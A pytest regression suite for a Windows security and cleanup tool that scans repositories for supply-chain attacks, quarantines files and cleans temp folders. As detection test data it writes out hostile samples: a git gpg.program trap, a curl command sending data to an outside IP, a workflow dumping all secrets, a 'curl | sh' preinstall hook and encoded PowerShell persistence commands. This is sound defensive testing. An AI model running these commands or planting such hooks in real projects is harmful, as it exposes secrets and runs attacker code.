"""Regression tests for hostile input, link handling, and failure recovery."""

from __future__ import annotations

import os
import subprocess
import sys
import threading
import time
from pathlib import Path
from types import SimpleNamespace
from typing import Any
from unittest.mock import MagicMock

import psutil
import pytest
import requests

from pywinguard.core import config, system
from pywinguard.core.backup import RegistryBackupManager, create_restore_point
from pywinguard.core.quarantine import (
    QuarantineError,
    QuarantineManager,
    QuarantineSecurityError,
)
from pywinguard.core.task_runner import BackgroundTaskRunner, TaskCompletedEvent
from pywinguard.debloat.apps import BloatwareManager
from pywinguard.debloat.telemetry import TelemetryManager
from pywinguard.optimizer.cleaner import CleanupManager
from pywinguard.optimizer.memory import _CpuUsageTracker, terminate_process
from pywinguard.optimizer.process_table import ProcessSample, read_process_table
from pywinguard.scanner.github_scanner import GitHubAuthError, GitHubScanner
from pywinguard.scanner.local_scanner import LocalScanner
from pywinguard.scanner.rule_engine import RuleEngine, RuleLoadError, decode_text

windows_only = pytest.mark.skipif(sys.platform != "win32", reason="Windows-specific behaviour")


def _make_junction(link: Path, target: Path) -> None:
    subprocess.run(
        ["cmd", "/c", "mklink", "/J", str(link), str(target)], check=True, capture_output=True
    )


def _symlink_or_skip(link: Path, target: Path) -> None:
    try:
        link.symlink_to(target)
    except OSError:
        pytest.skip("Creating symbolic links is not permitted on this machine")


# --------------------------------------------------------------------------- git and tools


def test_scanning_hostile_repo_does_not_run_its_configured_programs(tmp_path: Path) -> None:
    """log.showSignature + gpg.program in .git/config must not execute during a scan."""
    git = system.find_git()
    if git is None:
        pytest.skip("git is not installed")

    repo = tmp_path / "repo"
    marker = tmp_path / "executed"
    program = tmp_path / "evil.sh"
    program.write_text(f'#!/bin/sh\necho x > "{marker.as_posix()}"\n', encoding="utf-8")
    program.chmod(0o755)

    def _git(*args: str, stdin: str | None = None) -> str:
        done = subprocess.run(
            [git, "-C", str(repo), *args], input=stdin, capture_output=True, text=True, check=True
        )
        return done.stdout.strip()

    repo.mkdir()
    _git("init", "-q")
    tree = _git("mktree", stdin="")
    identity = "a <a@example.com> 1700000000 +0000"
    commit_file = tmp_path / "commit"
    commit_file.write_bytes(
        (
            f"tree {tree}\nauthor {identity}\ncommitter {identity}\n"
            "gpgsig -----BEGIN PGP SIGNATURE-----\n \n x\n -----END PGP SIGNATURE-----\n"
            "\nci: refresh build cache\n"
        ).encode()
    )
    commit = _git("hash-object", "-t", "commit", "-w", str(commit_file))
    _git("update-ref", "HEAD", commit)
    _git("config", "log.showSignature", "true")
    _git("config", "gpg.program", program.as_posix())

    # Prove the trap is live, so this test cannot pass for the wrong reason.
    _git("log", "-n1")
    assert marker.exists()
    marker.unlink()

    result = LocalScanner().scan_repository(repo)
    assert not marker.exists()
    assert result.errors == []
    assert "WFX-002" in {finding.rule_id for finding in result.findings}


@windows_only
def test_find_git_ignores_current_directory_and_relative_path_entries(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A git.exe planted in the scanned folder must never be selected."""
    (tmp_path / "git.exe").write_bytes(b"MZ")
    monkeypatch.chdir(tmp_path)
    monkeypatch.setenv("PATH", os.pathsep.join(("", ".", str(tmp_path / "missing"))))
    assert system.find_git() is None

    trusted = tmp_path / "trusted"
    trusted.mkdir()
    (trusted / "git.exe").write_bytes(b"MZ")
    monkeypatch.setenv("PATH", str(trusted))
    assert system.find_git() == str(trusted / "git.exe")


def test_resource_root_never_falls_back_to_current_directory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Rules planted in the current directory are ignored, installed ones are found."""
    (tmp_path / "cwd" / "rules").mkdir(parents=True)
    monkeypatch.chdir(tmp_path / "cwd")
    monkeypatch.setattr(config, "__file__", str(tmp_path / "a" / "b" / "c" / "d" / "config.py"))
    monkeypatch.setattr(config.sysconfig, "get_path", lambda *_a: str(tmp_path / "prefix"))
    assert config.get_resource_root() != (tmp_path / "cwd").resolve()

    installed = tmp_path / "prefix" / "share" / "pywinguard"
    (installed / "rules").mkdir(parents=True)
    assert config.get_resource_root() == installed.resolve()


# --------------------------------------------------------------------------- local scanner


@windows_only
def test_scheduled_tasks_are_read_on_translated_windows(monkeypatch: pytest.MonkeyPatch) -> None:
    """Task columns are found by position, and partial schtasks failures are reported."""
    header = '"Hote","Nom","Prochaine","Etat","Mode","Derniere","Resultat","Auteur","Tache"'
    command = r"node.exe C:\Users\d\AppData\Roaming\x\loader.js"
    row = rf'"PC","\Evil","N/A","Pret","I","N/A","0","me","{command}"'
    monkeypatch.setattr(
        subprocess,
        "run",
        lambda cmd, **_k: subprocess.CompletedProcess(
            cmd, 1, stdout=f"{header}\n{row}\n{header}\n{row}\n", stderr="ERROR: damaged task"
        ),
    )
    findings: list[Any] = []
    errors: list[str] = []
    LocalScanner()._scan_scheduled_tasks(findings, errors)
    assert {finding.rule_id for finding in findings} == {"PR-010"}
    assert findings[0].location == r"Scheduled Task: \Evil"
    assert "damaged task" in errors[0]


def test_padded_file_is_still_checked_and_reported(tmp_path: Path) -> None:
    """Padding a payload past the size cap must not hide it silently."""
    for name, content in (
        ("a", b"x" * 5000 + b"\nconst _0x12ab = 1;"),
        ("b", b"const _0x12ab = 1;\n" + b"x" * 5000),
    ):
        folder = tmp_path / name
        folder.mkdir()
        (folder / "postcss.config.js").write_bytes(content)

    result = LocalScanner(max_text_bytes=1000).scan_repository(tmp_path)
    assert [finding.rule_id for finding in result.findings] == ["PR-001", "PR-001"]
    assert len(result.errors) == 2


def test_utf16_scripts_are_decoded() -> None:
    """PowerShell's default UTF-16 output is readable by the text rules."""
    assert decode_text("powershell -enc".encode("utf-16")) == "powershell -enc"
    assert decode_text(b"\xef\xbb\xbfplain") == "plain"


def test_scanner_does_not_follow_or_quarantine_links_leaving_the_repo(tmp_path: Path) -> None:
    """A link in a repository must not expose or move a file outside of it."""
    outside = tmp_path / "secret.txt"
    outside.write_text("const _0x12ab = 1;", encoding="utf-8")
    repo = tmp_path / "repo"
    repo.mkdir()
    _symlink_or_skip(repo / "postcss.config.js", outside)
    _symlink_or_skip(repo / ".ci-x.sh", outside)

    result = LocalScanner().scan_repository(repo)
    assert [finding.rule_id for finding in result.findings] == ["WFX-003"]
    assert result.findings[0].quarantinable is False
    assert any("Not followed" in error for error in result.errors)

    with pytest.raises(QuarantineSecurityError):
        QuarantineManager(tmp_path / "vault").quarantine_file(repo / ".ci-x.sh", rule_id="WFX-003")
    assert outside.exists()


@pytest.mark.parametrize(
    ("target", "text", "rel_path", "rule_id"),
    [
        ("workflow_content", "env: ${{ toJSON(secrets) }}", None, "GA-004"),
        ("workflow_content", "curl -d x http://203.0.113.9/c", None, "GA-004"),
        ("workflow_content", "Cache Cleanup\nruns-on: [self-hosted, x64]", None, "GA-002"),
        ("workflow_content", "Cache Cleanup\nruns-on:\n  - self-hosted", None, "GA-002"),
        ("workflow_content", "fetch-depth: 0\ngit log --all -p", None, "GA-003"),
        ("git_commit_message", "ci: restore", None, "WFX-006"),
        ("git_commit_message", "ci: cleanup (#12)\n\nbody", None, "WFX-006"),
        ("file_content", '{"preinstall": "curl x | sh"}', "package.json", "WFX-004"),
        (
            "windows_persistence",
            r'"C:\Program Files\nodejs\node.exe" "C:\Users\d\AppData\Roaming\x\a.js"',
            None,
            "PR-010",
        ),
        ("windows_persistence", "powershell.exe -ec " + "SQBF" * 8, None, "PR-010"),
    ],
)
def test_rules_detect_attack_variants(
    target: str, text: str, rel_path: str | None, rule_id: str
) -> None:
    """Common spellings of each attack are detected."""
    findings = RuleEngine().evaluate_text(target, text, location="x", rel_path=rel_path)
    assert rule_id in {finding.rule_id for finding in findings}


@pytest.mark.parametrize(
    ("target", "text", "rel_path"),
    [
        ("workflow_content", "run: curl -f http://127.0.0.1:8080/health", None),
        ("workflow_content", "fetch-depth: 0\ngit log --all --pretty=%s", None),
        ("git_commit_message", "ci: cleanup unused jobs", None),
        ("git_commit_message", "ci: restore npm cache between jobs", None),
        (
            "file_content",
            '{"postinstall": "husky install", "release": "git push --follow-tags"}',
            "package.json",
        ),
        (
            "windows_persistence",
            r"node.exe C:\Users\d\AppData\Roaming\npm\node_modules\typescript\bin\tsc.js",
            None,
        ),
        (
            "windows_persistence",
            r"node.exe C:\Users\d\AppData\Local\Tool\node.exe C:\projects\app\server.js",
            None,
        ),
        ("windows_persistence", "powershell.exe -ExecutionPolicy Bypass -File a.ps1", None),
    ],
)
def test_rules_ignore_ordinary_developer_activity(
    target: str, text: str, rel_path: str | None
) -> None:
    """Everyday commits, scripts, and processes are not reported as attacks."""
    assert RuleEngine().evaluate_text(target, text, location="x", rel_path=rel_path) == []


def test_empty_or_malformed_rules_are_rejected(tmp_path: Path) -> None:
    """Missing detection data must fail loudly instead of reporting every scan as clean."""
    with pytest.raises(RuleLoadError, match="No threat rules"):
        RuleEngine(rules_dir=tmp_path)
    for broken in ("[]", '{"rules": [{"id": "X-1"}]}', "\xff"):
        (tmp_path / "broken.json").write_text(broken, encoding="latin-1")
        with pytest.raises(RuleLoadError):
            RuleEngine(rules_dir=tmp_path)


# --------------------------------------------------------------------------- GitHub scanner


def _response(status: int, payload: Any = None, headers: dict[str, str] | None = None) -> MagicMock:
    response = MagicMock(spec=requests.Response)
    response.status_code = status
    response.headers = headers or {}
    response.text = ""
    response.json.return_value = payload
    return response


def _github(routes: Any) -> GitHubScanner:
    session = MagicMock(spec=requests.Session)
    session.get.side_effect = routes
    return GitHubScanner(session=session)


def test_github_scan_continues_after_one_repository_fails() -> None:
    """A blocked repository is reported while the others are still scanned."""

    def _routes(url: str, **_kwargs: Any) -> MagicMock:
        if url.endswith("/users/octo/repos"):
            return _response(200, [{"full_name": "octo/blocked"}, {"full_name": "octo/ok"}])
        if "/octo/blocked/" in url:
            return _response(451)
        if url.endswith("/branches"):
            return _response(200, [{"name": "wfx-docs"}])
        return _response(200, [])

    result = _github(_routes).scan_owned_repositories(username="octo")
    assert [finding.rule_id for finding in result.findings] == ["WFX-001"]
    assert result.scanned_repos == 1
    assert any("octo/blocked" in error for error in result.errors)


def test_github_rate_limit_keeps_earlier_findings() -> None:
    """Hitting the rate limit midway returns what was already found."""

    def _routes(url: str, **_kwargs: Any) -> MagicMock:
        if url.endswith("/users/octo/repos"):
            return _response(200, [{"full_name": "octo/one"}, {"full_name": "octo/two"}])
        if "/octo/two/" in url:
            return _response(403, headers={"X-RateLimit-Remaining": "0"})
        if url.endswith("/branches"):
            return _response(200, [{"name": "wfx-docs"}])
        return _response(200, [])

    result = _github(_routes).scan_owned_repositories(username="octo")
    assert len(result.findings) == 1
    assert "rate limit" in result.errors[-1]


def test_github_branches_are_paginated_and_large_files_reported() -> None:
    """Branches past the first page are checked, and withheld file content is reported."""

    def _routes(url: str, **kwargs: Any) -> MagicMock:
        if url.endswith("/users/octo/repos"):
            return _response(200, [{"full_name": "octo/big"}, {"full_name": "octo/more"}])
        if url.endswith("/branches"):
            first = [{"name": f"b{index}"} for index in range(100)]
            return _response(
                200, first if kwargs["params"]["page"] == 1 else [{"name": "wfx-docs"}]
            )
        if url.endswith("/contents"):
            return _response(200, [{"type": "file", "path": "package.json"}])
        if url.endswith("/contents/package.json"):
            return _response(200, {"encoding": "none", "content": ""})
        return _response(200, [])

    result = _github(_routes).scan_owned_repositories(username="octo", max_repos=1)
    assert result.truncated is True
    assert [finding.rule_id for finding in result.findings] == ["WFX-001"]
    assert any("too large" in error for error in result.errors)


def test_invalid_github_token_is_rejected_without_being_echoed() -> None:
    """requests would quote a malformed header value, including the token, in its error."""
    with pytest.raises(GitHubAuthError) as caught:
        GitHubScanner().scan_owned_repositories(token="ghp_secret\nvalue")
    assert "ghp_secret" not in str(caught.value)


# --------------------------------------------------------------------------- quarantine


def test_corrupt_manifest_leaves_the_flagged_file_in_place(tmp_path: Path) -> None:
    """A file must not vanish into a vault whose manifest cannot record it."""
    manager = QuarantineManager(tmp_path / "vault")
    manager.quarantine_dir.mkdir()
    manager.manifest_path.write_bytes(b"\xff\xfe broken")
    target = tmp_path / "evil.js"
    target.write_text("x", encoding="utf-8")
    with pytest.raises(QuarantineError):
        manager.quarantine_file(target, rule_id="PR-001")
    assert target.exists()


def test_failed_restore_keeps_existing_file_and_payload(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """An overwrite that fails midway loses neither the current file nor the payload."""
    target = tmp_path / "tasks.json"
    target.write_text("old", encoding="utf-8")
    manager = QuarantineManager(tmp_path / "vault")
    entry = manager.quarantine_file(target, rule_id="PR-002")
    target.write_text("current", encoding="utf-8")

    def _fail(*_args: object) -> None:
        raise PermissionError("locked")

    monkeypatch.setattr("pywinguard.core.quarantine.os.replace", _fail)
    with pytest.raises(QuarantineError):
        manager.restore_file(entry.quarantine_id, overwrite=True)
    monkeypatch.undo()

    assert target.read_text(encoding="utf-8") == "current"
    assert list(tmp_path.glob(".*restore")) == []
    manager.restore_file(entry.quarantine_id, overwrite=True)
    assert target.read_text(encoding="utf-8") == "old"


# --------------------------------------------------------------------------- cleanup and memory


@windows_only
def test_cleanup_does_not_cross_junctions_and_removes_empty_folders(tmp_path: Path) -> None:
    """Files behind a junction survive, while emptied top-level folders are removed."""
    documents = tmp_path / "documents"
    documents.mkdir()
    (documents / "thesis.txt").write_text("keep", encoding="utf-8")
    cache = tmp_path / "cache"
    (cache / "old" / "deep").mkdir(parents=True)
    (cache / "old" / "deep" / "f.tmp").write_text("x", encoding="utf-8")
    _make_junction(cache / "link", documents)
    assert system.is_link_like(cache / "link")

    cleaner = CleanupManager(
        target_paths_override={"windows_temp": [cache]}, temp_min_age_seconds=0
    )
    assert cleaner.preview_cleanup(["windows_temp"]).total_files == 1
    assert cleaner.run_cleanup(["windows_temp"]).deleted_files == 1
    assert (documents / "thesis.txt").exists()
    assert not (cache / "old").exists()
    assert cache.is_dir()


def test_cleanup_spares_the_running_executables_own_files(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The one-file build unpacks into %TEMP% and must not delete itself."""
    bundle = tmp_path / "_MEI123"
    bundle.mkdir()
    (bundle / "rules.json").write_text("{}", encoding="utf-8")
    (tmp_path / "junk.tmp").write_text("x", encoding="utf-8")
    monkeypatch.setattr(sys, "_MEIPASS", str(bundle), raising=False)
    cleaner = CleanupManager(
        target_paths_override={"windows_temp": [tmp_path]}, temp_min_age_seconds=0
    )
    assert cleaner.run_cleanup(["windows_temp"]).deleted_files == 1
    assert (bundle / "rules.json").exists()


def test_temp_cleanup_keeps_files_and_folders_from_the_last_day(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Fresh temp items survive, old ones go, and package caches have no age limit."""
    temp, npm = tmp_path / "temp", tmp_path / "npm"
    (temp / "installer" / "empty").mkdir(parents=True)
    npm.mkdir()
    fresh = temp / "installer" / "setup.dat"
    fresh.write_bytes(b"x" * 10)
    # Unpacked just now, but carrying the date it was packaged years ago.
    os.utime(fresh, (1_000_000_000, 1_000_000_000))
    (npm / "pkg.tgz").write_bytes(b"x")

    cleaner = CleanupManager(target_paths_override={"windows_temp": [temp], "npm_cache": [npm]})
    preview = cleaner.preview_cleanup(["windows_temp", "npm_cache"])
    assert (preview.total_files, preview.skipped_recent) == (1, 1)
    result = cleaner.run_cleanup(["windows_temp", "npm_cache"])
    assert (result.deleted_files, result.skipped_recent) == (1, 1)
    assert fresh.exists()
    assert (temp / "installer" / "empty").is_dir()
    assert not (npm / "pkg.tgz").exists()

    two_days_later = time.time() + 2 * 24 * 60 * 60
    monkeypatch.setattr("pywinguard.optimizer.cleaner.time.time", lambda: two_days_later)
    assert cleaner.preview_cleanup(["windows_temp"]).total_bytes == 10
    assert cleaner.run_cleanup(["windows_temp"]).deleted_files == 1
    assert list(temp.iterdir()) == []


def test_cleanup_refuses_personal_and_drive_roots(tmp_path: Path) -> None:
    """A misconfigured TEMP variable must not wipe a profile."""
    (tmp_path / "keep.txt").write_text("x", encoding="utf-8")
    cleaner = CleanupManager(env={"TEMP": str(tmp_path), "APPDATA": str(tmp_path / "Roaming")})
    result = cleaner.run_cleanup(["windows_temp"])
    assert (tmp_path / "keep.txt").exists()
    assert result.deleted_files == 0
    assert "Refused" in result.errors[0]
    assert cleaner._is_unsafe_root(Path(tmp_path.anchor))


def test_terminate_refuses_a_reused_pid(monkeypatch: pytest.MonkeyPatch) -> None:
    """A PID now owned by another program is left alone."""
    process = MagicMock()
    process.name.return_value = "editor.exe"
    monkeypatch.setattr("psutil.Process", lambda _pid: process)
    assert terminate_process(5555, expected_name="chrome.exe").success is False
    process.terminate.assert_not_called()


@windows_only
def test_process_table_agrees_with_psutil() -> None:
    """The single-call process list reports the same facts as psutil."""
    samples = {item.pid: item for item in read_process_table() or []}
    own = samples[os.getpid()]
    process = psutil.Process()
    assert own.name.lower() == process.name().lower()
    assert own.working_set_bytes == pytest.approx(process.memory_info().rss, rel=0.25)
    assert own.cpu_seconds == pytest.approx(sum(process.cpu_times()[:2]), abs=1.0)
    assert len(samples) == pytest.approx(len(psutil.pids()), abs=25)


def test_cpu_usage_is_a_share_of_all_cores(monkeypatch: pytest.MonkeyPatch) -> None:
    """One fully busy core out of four is 25%, and a reused PID starts from zero."""
    clock = iter((100.0, 102.0))
    monkeypatch.setattr("pywinguard.optimizer.memory.time.monotonic", lambda: next(clock))
    monkeypatch.setattr("psutil.cpu_count", lambda: 4)
    tracker = _CpuUsageTracker()
    before = [ProcessSample(1, "a", 0, 5.0, 10), ProcessSample(2, "b", 0, 5.0, 10)]
    after = [ProcessSample(1, "a", 0, 7.0, 10), ProcessSample(2, "c", 0, 9.0, 99)]
    assert tracker.update(before) == {}
    assert tracker.update(after) == {1: 25.0}


# --------------------------------------------------------------------------- task runner


def test_task_cancelled_while_queued_still_reports_completion() -> None:
    """Otherwise the progress bar would wait for it forever."""
    release = threading.Event()
    with BackgroundTaskRunner(max_workers=1) as runner:
        runner.submit(release.wait, 5, task_id="busy")
        queued = runner.submit(lambda: "never", task_id="queued")
        queued.cancel()
        events = runner.poll_events()
        release.set()
    assert events == [TaskCompletedEvent(task_id="queued", result=None, cancelled=True)]


def test_uninterruptible_task_is_not_reported_as_cancelled() -> None:
    """Registry changes that completed must not be presented as cancelled."""
    started, release = threading.Event(), threading.Event()

    def _work() -> str:
        started.set()
        release.wait(5)
        return "done"

    with BackgroundTaskRunner(max_workers=1) as runner:
        handle = runner.submit(_work)
        assert started.wait(5)
        handle.cancel()
        release.set()
        assert handle.future.result(5) == "done"
        assert runner.poll_events()[-1].cancelled is False


# --------------------------------------------------------------------------- registry and apps


class _Registry:
    """Minimal in-memory winreg holding one value, optionally unreadable."""

    HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE = "HKCU", "HKLM"
    KEY_READ, KEY_SET_VALUE = 1, 2
    REG_SZ, REG_EXPAND_SZ, REG_BINARY, REG_DWORD, REG_QWORD = 1, 2, 3, 4, 11

    def __init__(self, value: tuple[Any, int] | None, *, unreadable: bool = False) -> None:
        self.value = value
        self.unreadable = unreadable

    def OpenKey(self, *_args: Any) -> Any:
        if self.unreadable:
            raise PermissionError("denied")
        return MagicMock()

    CreateKeyEx = OpenKey

    def QueryValueEx(self, *_args: Any) -> tuple[Any, int]:
        if self.value is None:
            raise FileNotFoundError
        return self.value

    def SetValueEx(self, _key: Any, _name: str, _reserved: int, kind: int, value: Any) -> None:
        self.value = (value, kind)

    def DeleteValue(self, *_args: Any) -> None:
        self.value = None


def _telemetry(tmp_path: Path, registry: _Registry) -> tuple[TelemetryManager, list[Any]]:
    manager = TelemetryManager(
        backup_manager=RegistryBackupManager(tmp_path / "backups"), winreg_module=registry
    )
    return manager, manager.filter_tweaks(tweak_ids=["disable-advertising-id"])


def test_applying_twice_keeps_the_undo_backup_useful(tmp_path: Path) -> None:
    """A second Apply must not create a newer backup of the already changed value."""
    registry = _Registry((1, _Registry.REG_DWORD))
    manager, tweaks = _telemetry(tmp_path, registry)
    assert manager.apply_tweaks(tweaks).applied_ids
    again = manager.apply_tweaks(tweaks)
    assert again.already_applied_ids == ["disable-advertising-id"]
    assert again.backup_path is None

    newest = manager.backup_manager.list_backups()[0]
    manager.revert_from_backup(newest.backup_path)
    assert registry.value == (1, _Registry.REG_DWORD)


@pytest.mark.parametrize(
    "registry",
    [_Registry((b"\x01", _Registry.REG_BINARY)), _Registry((1, 4), unreadable=True)],
)
def test_values_that_cannot_be_backed_up_are_left_alone(
    tmp_path: Path, registry: _Registry
) -> None:
    """Recording them as absent would make a later revert delete user data."""
    before = registry.value
    manager, tweaks = _telemetry(tmp_path, registry)
    result = manager.apply_tweaks(tweaks)
    assert "cannot be backed up" in result.failed["disable-advertising-id"]
    assert registry.value == before
    assert result.backup_path is None


def test_damaged_backup_files_are_skipped(tmp_path: Path) -> None:
    """One unreadable backup must not stop the app from starting."""
    manager = RegistryBackupManager(tmp_path)
    (tmp_path / "reg_backup_1.json").write_text("[]", encoding="utf-8")
    (tmp_path / "reg_backup_2.json").write_bytes(b"\xff\xff")
    manager.save_backup([])
    assert len(manager.list_backups()) == 1


@windows_only
def test_restore_point_skipped_by_windows_is_not_reported_as_created(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Windows reports its 24-hour limit only as a warning, so warnings must be fatal."""
    commands: list[list[str]] = []
    monkeypatch.setattr("pywinguard.core.backup.is_admin", lambda: True)
    monkeypatch.setattr(
        subprocess,
        "run",
        lambda cmd, **_k: commands.append(cmd) or subprocess.CompletedProcess(cmd, 1, "", "limit"),
    )
    assert create_restore_point().created is False
    assert "-WarningAction Stop" in commands[0][-1]


@windows_only
def test_app_removal_can_be_cancelled_and_reports_incomplete_removal(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Deprovisioning failures are surfaced and cancelling stops before the next app."""
    cancel = threading.Event()

    def _run(cmd: list[str], **_kwargs: Any) -> subprocess.CompletedProcess[str]:
        if "Provisioned" in cmd[-1]:
            cancel.set()
            return subprocess.CompletedProcess(cmd, 1, "", "needs elevation")
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(subprocess, "run", _run)
    result = BloatwareManager().remove_apps(
        ["Microsoft.BingNews", "Microsoft.BingWeather"], cancel_event=cancel
    )
    assert result.removed_ids == ["Microsoft.BingNews"]
    assert result.cancelled is True
    assert "needs elevation" in result.warnings[0]


def test_external_tools_run_without_shell_or_console_window(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The windowed executable must not flash a console for every helper process."""
    seen: dict[str, Any] = {}
    monkeypatch.setattr(subprocess, "run", lambda _cmd, **kwargs: seen.update(kwargs))
    system.run_tool(["tool"], timeout=1)
    assert seen["shell"] is False
    assert seen["creationflags"] == getattr(subprocess, "CREATE_NO_WINDOW", 0)
    assert SimpleNamespace(**seen).stdin == subprocess.DEVNULL
